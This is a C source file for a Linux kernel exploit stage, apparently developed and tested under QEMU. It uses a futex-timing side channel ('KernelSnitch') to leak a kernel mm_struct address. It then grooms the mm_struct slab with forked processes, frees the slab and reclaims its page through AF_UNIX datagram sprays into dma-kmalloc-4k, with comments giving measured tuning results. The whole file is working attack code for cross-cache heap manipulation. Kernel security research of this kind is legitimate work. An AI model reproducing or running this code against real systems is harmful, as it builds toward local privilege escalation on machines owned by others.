#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/un.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define main ksnitch_main
#include "ksnitch.c"
#undef main

#define PAGE_SIZE_BYTES 4096u
#define SLABINFO_BUFFER_BYTES (256u * 1024u)
#define MAX_HELD_PROCESSES 4096
#define SPRAY_SOCKS 32
#define SPRAY_PER_SOCKET 8
#define SPRAY_BYTES 3776
#define SKB_SHARED_BYTES 0x140
#define SEED_SLABS 16
#define POST_FREE_HOLD_SECONDS 150
/* How many side-channel attempts to make inside one boot.  Each attempt costs
 * roughly 3-5 minutes under TCG (scan + teardown + rebuild + 252-base search),
 * so this is sized for the QEMU timeout, not for taste. */
#define KSNITCH_MAX_ATTEMPTS 3

/* Exported for work/mm-reclaim/verify-reclaim.gdb.
 *
 * The probe pauses right after the reclaim burst so the host can confirm --
 * from outside the guest -- that the freed mm_struct slab really was taken over
 * by the AF_UNIX skb allocations.  These globals exist only so the debugger has
 * stable symbols to read; nothing in the probe itself depends on them.
 *
 * page_struct is the struct page * for the target page.  Providing it here
 * avoids making the GDB script re-derive the vmemmap relation for a kernel
 * whose linear-map base moves at boot. */
volatile uint64_t g_reclaim_mm;
volatile uint64_t g_reclaim_page_va;
/* Left 0: the GDB script derives struct page * from page_va using the
 * kernel's own vmemmap relation, which is more trustworthy than anything the
 * probe could compute without kernel headers. */
volatile uint64_t g_reclaim_page_struct;
volatile uint64_t g_reclaim_marker;
volatile int      g_reclaim_hold;

_Static_assert(SPRAY_BYTES + SKB_SHARED_BYTES == 4096,
               "AF_UNIX datagram must fill one dma-kmalloc-4k object");

struct cache_info {
    long active;
    long total;
    long object_size;
    long objects_per_slab;
    long pages_per_slab;
    long slabs;
};

struct proc_ref {
    pid_t pid;
    int mem_fd;
};

struct shared_result {
    volatile int go;
    volatile int state;
    volatile uint64_t mm;
};

static int slabinfo_fd = -1;
static char slabinfo_buffer[SLABINFO_BUFFER_BYTES];
static int spray_sockets[2][SPRAY_SOCKS][2];
static unsigned spray_index;
static unsigned burst_index;
struct shared_result *g_shared_result;
volatile int g_target_pid;

static uint64_t probe_now_ms(void)
{
    struct timespec time;
    clock_gettime(CLOCK_MONOTONIC, &time);
    return (uint64_t)time.tv_sec * 1000 + (uint64_t)time.tv_nsec / 1000000;
}

static int cache_info(const char *wanted_name, struct cache_info *result)
{
    if (slabinfo_fd < 0) {
        slabinfo_fd = open("/proc/slabinfo", O_RDONLY | O_CLOEXEC);
        if (slabinfo_fd < 0)
            return -1;
    }
    if (lseek(slabinfo_fd, 0, SEEK_SET) < 0)
        return -1;

    size_t used = 0;
    while (used + 1 < sizeof(slabinfo_buffer)) {
        ssize_t count = read(slabinfo_fd, slabinfo_buffer + used,
                             sizeof(slabinfo_buffer) - used - 1);
        if (count < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        if (count == 0)
            break;
        used += (size_t)count;
    }
    if (used + 1 == sizeof(slabinfo_buffer)) {
        errno = EOVERFLOW;
        return -1;
    }
    slabinfo_buffer[used] = '\0';

    char *save = NULL;
    for (char *line = strtok_r(slabinfo_buffer, "\n", &save); line;
         line = strtok_r(NULL, "\n", &save)) {
        char name[64];
        struct cache_info found = {0};
        if (sscanf(line, "%63s %ld %ld %ld %ld %ld", name,
                   &found.active, &found.total, &found.object_size,
                   &found.objects_per_slab, &found.pages_per_slab) != 6 ||
            strcmp(name, wanted_name) != 0)
            continue;

        char *slabdata = strstr(line, ": slabdata ");
        if (!slabdata || sscanf(slabdata, ": slabdata %ld", &found.slabs) != 1) {
            errno = EPROTO;
            return -1;
        }
        *result = found;
        return 0;
    }

    errno = ENOENT;
    return -1;
}

static long cache_slabs(const char *name)
{
    struct cache_info info;
    return cache_info(name, &info) == 0 ? info.slabs : -1;
}

static int open_mem(pid_t pid)
{
    char path[64];
    snprintf(path, sizeof(path), "/proc/%d/mem", pid);
    return open(path, O_RDONLY | O_CLOEXEC);
}

static pid_t fork_sleeper(void)
{
    pid_t pid = fork();
    if (pid == 0) {
        prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0);
        if (getppid() == 1)
            _exit(0);
        for (;;)
            pause();
    }
    return pid;
}

/* Allocate one mm_struct and KEEP IT ALLOCATED.
 *
 * The child must stay alive: its mm_struct is what occupies a slot in the
 * mm_struct slab, and reachable_mm_slots is spent nowhere else.  An earlier
 * revision killed the child right after opening /proc/<pid>/mem and relied on
 * that fd alone to pin the mm; measured on this kernel (work/logs/
 * mm-slab-count-r27.log) that does NOT keep the slot: mm_struct stayed at
 * "slabdata 1" across 4096 forks, so the boundary scan below could never
 * detect the slab rollover and grooming aborted every run.
 *
 * Measured growth once the child survives: 1 slab (36 objects) per 36 live
 * children -- 64 live children took mm_struct from 1 to 3 slabs.
 */
static int start_sleeper_internal(struct proc_ref *process, int keep_live)
{
    process->pid = fork_sleeper();
    process->mem_fd = -1;
    if (process->pid <= 0)
        return -1;

    process->mem_fd = open_mem(process->pid);
    if (process->mem_fd >= 0) {
        if (!keep_live) {
            kill(process->pid, SIGKILL);
            waitpid(process->pid, NULL, 0);
            process->pid = -1;
        }
        return 0;
    }

    int saved_errno = errno;
    kill(process->pid, SIGKILL);
    waitpid(process->pid, NULL, 0);
    process->pid = -1;
    errno = saved_errno;
    return -1;
}

/* The default: child stays alive, holding one mm_struct slab slot. */
static int start_sleeper(struct proc_ref *process)
{
    return start_sleeper_internal(process, 1);
}

static int start_live_sleeper(struct proc_ref *process)
{
    return start_sleeper_internal(process, 1);
}

static void kill_processes(struct proc_ref *processes, size_t count)
{
    for (size_t i = 0; i < count; i++)
        if (processes[i].pid > 0)
            kill(processes[i].pid, SIGKILL);
    for (size_t i = 0; i < count; i++) {
        if (processes[i].pid > 0)
            waitpid(processes[i].pid, NULL, 0);
        processes[i].pid = -1;
    }
}

static void close_process_fds(struct proc_ref *processes, size_t count)
{
    for (size_t i = 0; i < count; i++) {
        if (processes[i].mem_fd >= 0)
            close(processes[i].mem_fd);
        processes[i].mem_fd = -1;
    }
}

static int setup_sockets(void)
{
    int buffer_size = 1 << 20;
    for (unsigned kind = 0; kind < 2; kind++) {
        for (unsigned i = 0; i < SPRAY_SOCKS; i++) {
            int *pair = spray_sockets[kind][i];
            if (socketpair(AF_UNIX, SOCK_DGRAM, 0, pair) < 0)
                return -1;
            setsockopt(pair[0], SOL_SOCKET, SO_SNDBUF,
                       &buffer_size, sizeof(buffer_size));
            setsockopt(pair[1], SOL_SOCKET, SO_RCVBUF,
                       &buffer_size, sizeof(buffer_size));
        }
    }
    return 0;
}

static int send_prefill(const unsigned char *payload)
{
    unsigned socket_index = (spray_index / SPRAY_PER_SOCKET) % SPRAY_SOCKS;
    spray_index++;
    int *pair = spray_sockets[0][socket_index];
    return send(pair[0], payload, SPRAY_BYTES, MSG_DONTWAIT) == SPRAY_BYTES ? 0 : -1;
}

static int send_burst(const unsigned char *payload)
{
    unsigned socket_index = burst_index++ % SPRAY_SOCKS;
    int *pair = spray_sockets[1][socket_index];
    return send(pair[0], payload, SPRAY_BYTES, MSG_DONTWAIT) == SPRAY_BYTES ? 0 : -1;
}

static int prefill_dma_cache(const unsigned char *payload)
{
    long initial_slabs = cache_slabs("dma-kmalloc-4k");
    if (initial_slabs < 0)
        return -1;

    for (int sends = 0; sends < 400; sends++) {
        if (send_prefill(payload) < 0)
            return -1;
        long current_slabs = cache_slabs("dma-kmalloc-4k");
        if (current_slabs < 0)
            return -1;
        if (current_slabs > initial_slabs) {
            for (int i = 0; i < 7; i++)
                if (send_prefill(payload) < 0)
                    return -1;
            return sends + 8;
        }
    }
    errno = ETIMEDOUT;
    return -1;
}

static int start_ksnitch_child(struct shared_result *shared,
                               const char *range_start, const char *range_end,
                               struct proc_ref *process)
{
    pid_t pid = fork();
    if (pid < 0)
        return -1;
    if (pid == 0) {
        prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0);
        while (!__atomic_load_n(&shared->go, __ATOMIC_ACQUIRE))
            sched_yield();
        char *arguments[] = {"ksnitch", (char *)range_start,
                             (char *)range_end, NULL};
        ksnitch_set_shared_result(&shared->mm, &shared->state);
        int status = ksnitch_main(3, arguments);
        if (!__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE))
            __atomic_store_n(&shared->state, status == 0 ? -2 : -3,
                             __ATOMIC_RELEASE);
        _exit(status);
    }

    process->pid = pid;
    process->mem_fd = open_mem(pid);
    if (process->mem_fd < 0) {
        int saved_errno = errno;
        kill(pid, SIGKILL);
        waitpid(pid, NULL, 0);
        process->pid = -1;
        errno = saved_errno;
        return -1;
    }
    __atomic_store_n(&shared->go, 1, __ATOMIC_RELEASE);
    return 0;
}

__attribute__((noinline))
static void wait_for_gdb_mm(struct shared_result *shared)
{
    printf("[gdb] waiting for host to set target mm; target_pid=%d shared=%p\n",
           g_target_pid, (void *)shared);
    uint64_t start = probe_now_ms();
    while (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) == 0 &&
           probe_now_ms() - start < 180000)
        usleep(10000);
}

static void close_all_sockets(void)
{
    for (unsigned kind = 0; kind < 2; kind++)
        for (unsigned i = 0; i < SPRAY_SOCKS; i++) {
            close(spray_sockets[kind][i][0]);
            close(spray_sockets[kind][i][1]);
        }
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    int gdb_mode = argc == 4 && strcmp(argv[3], "gdb") == 0;
    if (argc != 3 && !gdb_mode) {
        fprintf(stderr, "usage: %s KERNEL_VA_START KERNEL_VA_END [gdb]\n", argv[0]);
        return 2;
    }

    cpu_set_t affinity;
    CPU_ZERO(&affinity);
    CPU_SET(2, &affinity);
    if (sched_setaffinity(0, sizeof(affinity), &affinity) < 0) {
        perror("sched_setaffinity");
        return 1;
    }

    struct rlimit file_limit;
    if (getrlimit(RLIMIT_NOFILE, &file_limit) == 0) {
        file_limit.rlim_cur = file_limit.rlim_max;
        setrlimit(RLIMIT_NOFILE, &file_limit);
    }

    struct cache_info mm_cache;
    struct cache_info dma_cache;
    if (cache_info("mm_struct", &mm_cache) < 0 ||
        cache_info("dma-kmalloc-4k", &dma_cache) < 0) {
        perror("read slab cache geometry");
        return 1;
    }
    uint64_t slab_bytes = (uint64_t)mm_cache.pages_per_slab * PAGE_SIZE_BYTES;
    if (!mm_cache.objects_per_slab || !slab_bytes ||
        dma_cache.object_size != 4096 || dma_cache.objects_per_slab != 8 ||
        dma_cache.pages_per_slab != 8) {
        fprintf(stderr, "unsupported slab geometry mm=%ld/%ld pages=%ld dma=%ld/%ld pages=%ld\n",
                mm_cache.object_size, mm_cache.objects_per_slab,
                mm_cache.pages_per_slab, dma_cache.object_size,
                dma_cache.objects_per_slab, dma_cache.pages_per_slab);
        return 1;
    }
    printf("[probe] uid=%d mm_struct size=%ld objs/slab=%ld slab_bytes=%llu slabs=%ld\n",
           getuid(), mm_cache.object_size, mm_cache.objects_per_slab,
           (unsigned long long)slab_bytes, mm_cache.slabs);
    printf("[probe] dma-kmalloc-4k size=%ld objs/slab=%ld pages/slab=%ld slabs=%ld\n",
           dma_cache.object_size, dma_cache.objects_per_slab,
           dma_cache.pages_per_slab, dma_cache.slabs);

    for (unsigned kind = 0; kind < 2; kind++)
        for (unsigned i = 0; i < SPRAY_SOCKS; i++)
            spray_sockets[kind][i][0] = spray_sockets[kind][i][1] = -1;

    struct proc_ref *held = calloc(MAX_HELD_PROCESSES, sizeof(*held));
    if (!held) {
        perror("calloc held processes");
        return 1;
    }
    for (size_t i = 0; i < MAX_HELD_PROCESSES; i++)
        held[i].mem_fd = -1;

    struct proc_ref boundary = {.pid = -1, .mem_fd = -1};
    /* Declared here, not where it is first assigned, because fail_with_leak:
     * below is reachable from labels that appear before the assignment and
     * the cleanup path closes leak.mem_fd. */
    struct proc_ref leak = {.pid = -1, .mem_fd = -1};
    size_t held_count = 0;
    long previous_slabs = mm_cache.slabs;
    for (size_t i = 0; i < MAX_HELD_PROCESSES; i++) {
        struct proc_ref candidate = {.pid = -1, .mem_fd = -1};
        if (start_sleeper(&candidate) < 0) {
            perror("find mm_struct slab boundary");
            goto fail_before_leak;
        }
        long current_slabs = cache_slabs("mm_struct");
        if (current_slabs < 0) {
            perror("read mm_struct slab count");
            kill(candidate.pid, SIGKILL);
            waitpid(candidate.pid, NULL, 0);
            close(candidate.mem_fd);
            goto fail_before_leak;
        }
        if (current_slabs > previous_slabs) {
            boundary = candidate;
            break;
        }
        held[held_count++] = candidate;
        previous_slabs = current_slabs;
    }
    if (boundary.pid < 0) {
        fprintf(stderr, "mm_struct slab boundary not found\n");
        goto fail_before_leak;
    }
    printf("[groom] boundary pid=%d previous_processes=%zu mm_slabs=%ld\n",
           boundary.pid, held_count, cache_slabs("mm_struct"));

    size_t objects_per_slab = (size_t)mm_cache.objects_per_slab;
    size_t pre_count = objects_per_slab - 2;
    struct proc_ref *pre = calloc(pre_count, sizeof(*pre));
    struct proc_ref *post = calloc(objects_per_slab, sizeof(*post));
    struct proc_ref *seeds = calloc(SEED_SLABS * objects_per_slab, sizeof(*seeds));
    struct shared_result *shared = mmap(NULL, PAGE_SIZE_BYTES,
        PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    unsigned char *payload = malloc(SPRAY_BYTES);
    if (!pre || !post || !seeds || shared == MAP_FAILED || !payload) {
        perror("allocate grooming state");
        goto fail_before_leak;
    }
    memset(shared, 0, PAGE_SIZE_BYTES);
    for (size_t i = 0; i < pre_count; i++) pre[i].mem_fd = -1;
    for (size_t i = 0; i < objects_per_slab; i++) post[i].mem_fd = -1;
    for (size_t i = 0; i < SEED_SLABS * objects_per_slab; i++) seeds[i].mem_fd = -1;
    memset(payload, 0x41, SPRAY_BYTES);
    *(uint64_t *)payload = 0x4d4d5245434c3031ull;
    *(uint64_t *)(payload + 8) = 0x484d415f414c3030ull;

    if (gdb_mode) {
        if (start_live_sleeper(&held[held_count]) < 0) {
            perror("start GDB target child");
            goto fail_grooming;
        }
        g_shared_result = shared;
        g_target_pid = held[held_count].pid;
        printf("GDB_MM_TARGET pid=%d\n", g_target_pid);
    } else {
        /* The timing channel is probabilistic under TCG: measured success
         * rates this round were 0, 9 and 12 confirmed collisions out of ~100
         * slow addresses (work/logs/ks-r28-1.log, ks-r28-2.log,
         * ks-standalone-r27s.log).  A run with 0 confirmations is a normal
         * outcome, not a bug, so retry inside the same boot instead of
         * burning a whole 10-minute QEMU cycle on one attempt. */
        int attempt = 0;
        for (;;) {
            attempt++;
            __atomic_store_n(&shared->state, 0, __ATOMIC_RELEASE);
            shared->mm = 0;
            if (start_ksnitch_child(shared, argv[1], argv[2],
                                    &held[held_count]) < 0) {
                perror("start KernelSnitch child");
                goto fail_grooming;
            }
            uint64_t wait_start = probe_now_ms();
            while (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) == 0 &&
                   probe_now_ms() - wait_start < 300000)
                usleep(10000);
            int st = __atomic_load_n(&shared->state, __ATOMIC_ACQUIRE);
            if (st == 1 && shared->mm)
                break;
            if (attempt >= KSNITCH_MAX_ATTEMPTS) {
                fprintf(stderr, "KernelSnitch gave up after %d attempts "
                        "(state=%d mm=%#llx)\n", attempt, st,
                        (unsigned long long)shared->mm);
                goto fail_with_leak;
            }
            printf("[leak] attempt %d found no usable mm (state=%d), retrying\n",
                   attempt, st);
            fflush(stdout);
            if (held[held_count].pid > 0) {
                kill(held[held_count].pid, SIGKILL);
                waitpid(held[held_count].pid, NULL, 0);
            }
            if (held[held_count].mem_fd >= 0) {
                close(held[held_count].mem_fd);
                held[held_count].mem_fd = -1;
            }
            held[held_count].pid = -1;
        }
        printf("[leak] succeeded on attempt %d\n", attempt);
        fflush(stdout);
    }
    leak = held[held_count++];
    held[held_count - 1] = (struct proc_ref){.pid = -1, .mem_fd = -1};
    printf("[groom] target child pid=%d pre=%zu mm_slabs=%ld\n",
           leak.pid, pre_count, cache_slabs("mm_struct"));

    if (gdb_mode)
        wait_for_gdb_mm(shared);

    /* Grooming children are forked only AFTER the leak.
     *
     * Forking `pre` before the leak put ~35 runnable children on the same 8
     * vCPUs while KernelSnitch was timing futex buckets, and that is enough to
     * halve the signal: measured pile latency during the leak was 52-53us with
     * the children present versus 85-113us when the probe ran alone, and the
     * three retry attempts of work/logs/reclaim-r28b.log all confirmed 0
     * collisions because of it.
     *
     * The reference implementation leaks first too (ghost1.c: ks_worker(g_leak)
     * runs before the pre/post/seed forks). */
    for (size_t i = 0; i < pre_count; i++) {
        if (start_sleeper(&pre[i]) < 0) {
            perror("fill target mm_struct slab");
            goto fail_with_leak;
        }
    }

    /* `post` (one full slab) exists to roll the allocator into the NEXT slab,
     * which is what tells us where the target slab ends.  That is bookkeeping
     * for the free phase, not an input to the leak, so it is forked after the
     * leak too -- forking it here would put another 36 runnable tasks on the
     * vCPUs while KernelSnitch is timing futex buckets. */

    if (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) < 0) {
        fprintf(stderr, "KernelSnitch exited before seed grooming, state=%d\n",
                shared->state);
        goto fail_with_leak;
    }

    /* ---- do NOT fork the seed slabs yet ----
     *
     * KernelSnitch is a *timing* channel: it measures how long FUTEX_WAKE
     * takes on a congested bucket.  576 freshly forked children competing for
     * the same 8 TCG vCPUs both inflate the baseline and add jitter, and the
     * measurement is what decides whether mm is correct at all.
     *
     * Measured cost of getting this order wrong:
     *   ksnitch alone (no groom yet) : pile = 75380ns, 34.0x, 8/8 confirmed
     *   thick pile, 512 threads      : pile = 35300ns, 16.7x, 15 inconsistent
     *   thick pile, 128 threads      : pile = 27520ns, 13.1x,  1 confirmed
     * (work/logs/ksnitch-qemu-mm-verified.log, reclaim-r27g.log, reclaim-r27h.log)
     *
     * The seeds only matter for the *free* phase that follows a successful
     * leak, so they are forked after the leak comes back.  Their absence
     * during the scan does not change the slab geometry: they are allocated
     * to make partial lists non-empty so that SLUB will actually discard the
     * target slab, which happens later anyway.
     */

    /* In gdb mode the mm arrives from the host instead of the side channel,
     * so that path still needs the wait; the side-channel path above already
     * looped until it got one. */
    if (gdb_mode) {
        uint64_t wait_start = probe_now_ms();
        while (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) == 0 &&
               probe_now_ms() - wait_start < 180000)
            usleep(10000);
        if (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) != 1 || !shared->mm) {
            fprintf(stderr, "gdb never supplied an mm (state=%d)\n",
                    __atomic_load_n(&shared->state, __ATOMIC_ACQUIRE));
            goto fail_with_leak;
        }
    }
    uint64_t target_page = shared->mm & ~(slab_bytes - 1);
    printf("[leak] mm=%#llx target_page=%#llx state=%d\n",
           (unsigned long long)shared->mm,
           (unsigned long long)target_page, shared->state);

    /* Order matters from here on, and it is driven by what the page reclaim
     * needs rather than by convenience:
     *
     *   1. the leaker's mm must stay ALLOCATED while post/seeds are forked,
     *      because those are what reveal the target slab's extent and keep the
     *      partial lists non-empty;
     *   2. only then is the leaker killed, which is what drops its mm and
     *      makes the slab a discard candidate.
     *
     * Recipe: leak -> fork post (rolls into the NEXT slab) -> fork seeds
     * (saturate partial lists) -> kill leaker -> prefill dma cache -> burst.
     * This mirrors refs/ghostlock-hlk-al00/exploit/ghost1.c, which also keeps
     * `leak` alive until after the post/seed forks. */

    /* post: one full slab, so the allocator moves past the target slab. */
    for (size_t i = 0; i < objects_per_slab; i++) {
        if (start_sleeper(&post[i]) < 0) {
            perror("allocate post slab");
            goto fail_with_leak;
        }
    }
    printf("[groom] post=%zu mm_slabs=%ld\n",
           objects_per_slab, cache_slabs("mm_struct"));

    for (size_t i = 0; i < SEED_SLABS * objects_per_slab; i++) {
        if (start_sleeper(&seeds[i]) < 0) {
            perror("allocate seed slabs");
            goto fail_with_leak;
        }
    }
    printf("[groom] seeds=%u x %zu mm_slabs=%ld\n", SEED_SLABS,
           objects_per_slab, cache_slabs("mm_struct"));

    kill_processes(held, held_count - 1);
    if (boundary.pid > 0) {
        kill(boundary.pid, SIGKILL);
        waitpid(boundary.pid, NULL, 0);
    }
    boundary.pid = -1;
    kill_processes(pre, pre_count);
    kill_processes(post, objects_per_slab);
    kill_processes(seeds, SEED_SLABS * objects_per_slab);

    if (setup_sockets() < 0) {
        perror("socketpair");
        goto fail_after_leak;
    }

    unsigned char *aligned_payload = payload;
    long dma_before = cache_slabs("dma-kmalloc-4k");
    int prefill_sends = prefill_dma_cache(aligned_payload);
    long dma_prefilled = cache_slabs("dma-kmalloc-4k");
    long mm_before_free = cache_slabs("mm_struct");
    if (prefill_sends < 0) {
        perror("prefill dma-kmalloc-4k");
        goto fail_after_leak;
    }

    if (boundary.mem_fd >= 0) {
        close(boundary.mem_fd);
        boundary.mem_fd = -1;
    }
    for (size_t seed = 0; seed < SEED_SLABS; seed++) {
        struct proc_ref *first = &seeds[seed * objects_per_slab];
        if (first->mem_fd >= 0) {
            close(first->mem_fd);
            first->mem_fd = -1;
        }
    }
    close_process_fds(pre, pre_count);

    long mm_mid_free = cache_slabs("mm_struct");
    if (leak.mem_fd >= 0) {
        close(leak.mem_fd);
        leak.mem_fd = -1;
    }

    int burst_sends = 0;
    for (; burst_sends < SPRAY_SOCKS; burst_sends++)
        if (send_burst(aligned_payload) < 0)
            break;

    long dma_after_burst = cache_slabs("dma-kmalloc-4k");
    long mm_after_free = cache_slabs("mm_struct");
    printf("[reclaim] mm slabs %ld -> %ld -> %ld; dma slabs %ld -> %ld -> %ld; prefill=%d burst=%d\n",
           mm_before_free, mm_mid_free, mm_after_free,
           dma_before, dma_prefilled, dma_after_burst,
           prefill_sends, burst_sends);
    g_reclaim_mm = shared->mm;
    g_reclaim_page_va = target_page;
    g_reclaim_marker = *(uint64_t *)aligned_payload;
    g_reclaim_hold = 1;
    printf("RECLAIM_HOLD mm=%#llx page=%#llx marker=%#llx objects=8\n",
           (unsigned long long)shared->mm,
           (unsigned long long)target_page,
           (unsigned long long)*(uint64_t *)payload);
    printf("[probe] pausing %d seconds for host-side GDB inspection\n",
           POST_FREE_HOLD_SECONDS);
    sleep(POST_FREE_HOLD_SECONDS);

    close_process_fds(held, held_count - 1);
    close_process_fds(post, objects_per_slab);
    close_process_fds(seeds, SEED_SLABS * objects_per_slab);
    close_process_fds(held + held_count - 1, 1);
    close(boundary.mem_fd);
    close_all_sockets();
    free(payload);
    free(seeds);
    free(post);
    free(pre);
    free(held);
    munmap(shared, PAGE_SIZE_BYTES);
    return burst_sends == SPRAY_SOCKS ? 0 : 1;

fail_with_leak:
    kill_processes(held, held_count - 1);
    if (leak.pid > 0) {
        kill(leak.pid, SIGKILL);
        waitpid(leak.pid, NULL, 0);
    }
    close(leak.mem_fd);
fail_grooming:
    if (pre) {
        kill_processes(pre, pre_count);
        close_process_fds(pre, pre_count);
    }
    if (post) {
        kill_processes(post, objects_per_slab);
        close_process_fds(post, objects_per_slab);
    }
    if (seeds) {
        kill_processes(seeds, SEED_SLABS * objects_per_slab);
        close_process_fds(seeds, SEED_SLABS * objects_per_slab);
    }
    if (shared != MAP_FAILED)
        munmap(shared, PAGE_SIZE_BYTES);
    free(payload);
fail_before_leak:
    kill_processes(held, held_count);
    close_process_fds(held, held_count);
    if (boundary.pid > 0) {
        kill(boundary.pid, SIGKILL);
        waitpid(boundary.pid, NULL, 0);
    }
    if (boundary.mem_fd >= 0)
        close(boundary.mem_fd);
    close_all_sockets();
    free(held);
    return 1;

fail_after_leak:
    close(leak.mem_fd);
    close_process_fds(held, held_count - 1);
    close_process_fds(post, objects_per_slab);
    close_process_fds(seeds, SEED_SLABS * objects_per_slab);
    close_all_sockets();
    free(payload);
    free(seeds);
    free(post);
    free(pre);
    free(held);
    munmap(shared, PAGE_SIZE_BYTES);
    return 1;
}
